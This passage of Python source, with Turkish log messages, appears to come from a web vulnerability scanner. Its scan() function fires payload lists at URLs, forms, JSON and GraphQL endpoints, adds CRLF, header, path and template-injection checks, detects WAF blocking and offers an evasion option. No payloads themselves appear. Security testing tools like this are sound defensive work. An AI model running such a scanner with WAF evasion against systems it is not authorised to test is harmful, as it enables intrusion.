                        finds, _ = scan_url(client, item, payloads_list, None,
                                            evade, recall)
                    except Exception:
                        finds = None
                    if finds is not None:
                        state.mark(k, finds)
                        stats.setdefault("_late_finds", []).extend(finds)
                        runlog.get().event("ag-son-care-tarandi", u=str(item),
                                           bulgu=len(finds))
                        continue
                state.mark(k, [])
                stats["net_given_up"] = stats.get("net_given_up", 0) + 1
                stats.setdefault("net_given_up_hosts", []).append(str(item))
                runlog.get().event("ag-hatasi-birakildi", u=str(item),
                                   erisildi=reached)
        except Exception:
            pass


def scan(client, urls, threads=8, payloads_list=None, blind=None, post_forms=None,
         crlf=False, stop_on_confirm=False, evade=False, header_scan=False,
         json_forms=None, path_scan=False, multipart=False, json_templates=None,
         csti=False, graphql=None, dom_urls=None, prefilter=True, on_update=None,
         on_progress=None, do_harvest=False, recall=False, state=None,
         waf_retry_wait=None, hpp=False):
    result = {"findings": [], "dom": [], "dom_pages": [], "blind_sent": [],
              "interrupted": False}
    if state is not None:
        result["findings"].extend(state.findings)
        result["resumed_jobs"] = len(state.done)
    _STOP.clear()
    with _PATH_FUTILE_LOCK:
        _PATH_SEEN.clear()
    confirmed = set()
    lock = threading.Lock()
    stats = {"get_targets": 0, "net_fail": 0, "http_error": 0, "waf_blocked": 0,
             "worker_error": 0, "waf_retry": 0, "waf_retry_still": 0}
    blocked_map = {}
    net_failed = set()

    def run_get(u):
        if _STOP.is_set():
            return [], []
        if stop_on_confirm:
            with lock:
                if _host(u) in confirmed:
                    return [], []
        orig_blocked = None
        if prefilter:
            try:
                base = client.get(u)
            except Exception:
                base = None
            if base is None:
                with lock:
                    stats["net_fail"] += 1
                    net_failed.add(u)
                return [], []
            code = getattr(base, "status_code", 0)
            orig_blocked = waf.blocked(base)
            if orig_blocked:
                with lock:
                    stats["waf_blocked"] += 1
            elif code >= 400:
                with lock:
                    stats["http_error"] += 1
        blocked = []
        finds, blind_sent = scan_url(client, u, payloads_list, blind, evade, recall,
                                     orig_blocked=orig_blocked, blocked_out=blocked,
                                     hpp=hpp, crlf_quick=not crlf)
        if blocked:
            with lock:
                blocked_map[u] = blocked
        if crlf and not _STOP.is_set():
            finds = finds + crlf_mod.scan_crlf(client, u)
        if path_scan and not _STOP.is_set():
            finds = finds + scan_path(
                client, u, payloads_list, evade, recall,
                leaf_only=not recall and _path_scan_futile(client, u), dedupe=not recall)
        if header_scan and not _STOP.is_set():
            finds = finds + scan_headers(client, u, payloads_list, evade, recall=recall)
        if csti and not _STOP.is_set():
            finds = finds + scan_csti(client, u)
        if stop_on_confirm and finds:
            with lock:
                confirmed.add(_host(u))
        return finds, blind_sent

    jobs = []
    for u in urls:
        jobs.append(("GET", u))
    stats["get_targets"] = len(urls)
    for form in post_forms or []:
        jobs.append(("POST", form))
    for form in json_forms or []:
        jobs.append(("JSON", form))
    for form in json_templates or []:
        jobs.append(("JSONT", form))
    if graphql:
        jobs.append(("GQL", graphql))
    if state is not None:
        from .state import job_key
        jobs = [(k, it) for k, it in jobs if job_key(k, it) not in state.done]
    pool = cf.ThreadPoolExecutor(max_workers=max(1, threads))
    futures = {}
    get_ok = 0
    nf_items = []
    try:
        for kind, item in jobs:
            if kind == "GET":
                futures[pool.submit(run_get, item)] = ("GET", item)
            elif kind == "JSONT":
                futures[pool.submit(scan_json_template, client, item["action"],
                                    item["template"], payloads_list, evade,
                                    recall)] = ("JSONT", item)
            elif kind == "GQL":
                futures[pool.submit(scan_graphql, client, item["url"], item["query"],
                                    item.get("variables"), payloads_list, evade,
                                    recall)] = ("GQL", item)
            elif kind == "JSON":
                futures[pool.submit(scan_form, client, item["action"],
                                    item["fields"], payloads_list, blind, evade,
                                    True, False, item.get("values"), recall)] = ("JSON", item)
            else:
                futures[pool.submit(scan_form, client, item["action"],
                                    item["fields"], payloads_list, blind, evade,
                                    False, multipart or bool(item.get("multipart")),
                                    item.get("values"), recall,
                                    item.get("files"), item.get("page"),
                                    item.get("options"))] = ("POST", item)
        total = len(futures)
        done = 0
        for fut in cf.as_completed(futures):
            done += 1
            try:
                finds, blind_sent = fut.result()
            except Exception as exc:
                runlog.get().error("tarama-isi", exc, hedef=str(futures.get(fut))[:300])
                finds, blind_sent = [], []
                with lock:
                    stats["worker_error"] += 1
            result["findings"].extend(finds)
            result["blind_sent"].extend(blind_sent)
            if state is not None and not _STOP.is_set():
                try:
                    from .state import job_key
                    kind, item = futures[fut]
                    if kind == "GET" and item in blocked_map:
                        state.mark_waf_retry(item, blocked_map[item],
                                             _WAF_T.get(refine.host(item)))
                    if not (kind == "GET" and item in net_failed):
                        state.mark(job_key(kind, item), finds)
                    else:
                        nf_items.append(item)
                except Exception:
                    pass
            if futures[fut][0] == "GET" and futures[fut][1] not in net_failed:
                get_ok += 1
            if on_progress is not None:
                try:
                    on_progress(done, total, len(result["findings"]))
                except Exception:
                    pass
            if finds and on_update is not None:
                try:
                    on_update(result)
                except Exception:
                    pass
    except KeyboardInterrupt:
        result["interrupted"] = True
        _STOP.set()
        try:
            sys.stderr.write("\n[durduruldu] o ana kadarki sonuclar yaziliyor\n")
            sys.stderr.flush()
        except Exception:
            pass
    finally:
        try:
            pool.shutdown(wait=False, cancel_futures=True)
        except TypeError:
            pool.shutdown(wait=False)
    if state is not None and not result["interrupted"] and not _STOP.is_set() \
            and hasattr(state, "mark_netfail") and nf_items:
        _net_fail_limit(client, state, nf_items, net_failed, get_ok, stats,
                        payloads_list=payloads_list, evade=evade, recall=recall)
        late = stats.pop("_late_finds", None)
        if late:
            result["findings"].extend(late)
    if waf_retry_wait is not None and not result["interrupted"] and not _STOP.is_set():
        pending = dict(getattr(state, "waf_retry", None) or {}) if state is not None else {}
        pending.update(blocked_map)
        if state is not None:
            pending = {u: n for u, n in pending.items()
                       if "RETRY GET " + str(u) not in state.done}
        try:
            _waf_retry(client, pending, waf_retry_wait, result, stats, state,
                       payloads_list, evade, recall, prefilter, on_update,
                       seen_t=(getattr(state, "waf_t", None) if state is not None else None))
        except KeyboardInterrupt:
            result["interrupted"] = True
            _STOP.set()
    if not result["interrupted"] and state is not None and \
            getattr(state, "dompass", None) is not None:
        result["dom"] = [dict(x) for x in state.dompass[0]]
        result["dom_pages"].extend(dict(x) for x in state.dompass[1])
    elif not result["interrupted"]:
        try:
            result["dom"] = _dom_pass(client, dom_urls if dom_urls is not None else list(urls),
                                      pages_out=result["dom_pages"])
        except Exception as exc:
            runlog.get().error("dom-statik-gecis", exc)
            result["dom"] = []
        if state is not None and not _STOP.is_set() and hasattr(state, "mark_dompass"):
            try:
                state.mark_dompass(result["dom"], result["dom_pages"])
            except Exception:
                pass
    if do_harvest and not result["interrupted"]:
        try:
            result["harvest"] = harvest_pass(
                client, dom_urls if dom_urls is not None else list(urls))
        except Exception:
            result["harvest"] = {}
    result["findings"] = dedup_findings(result["findings"])
    result["coverage"] = stats
    return result
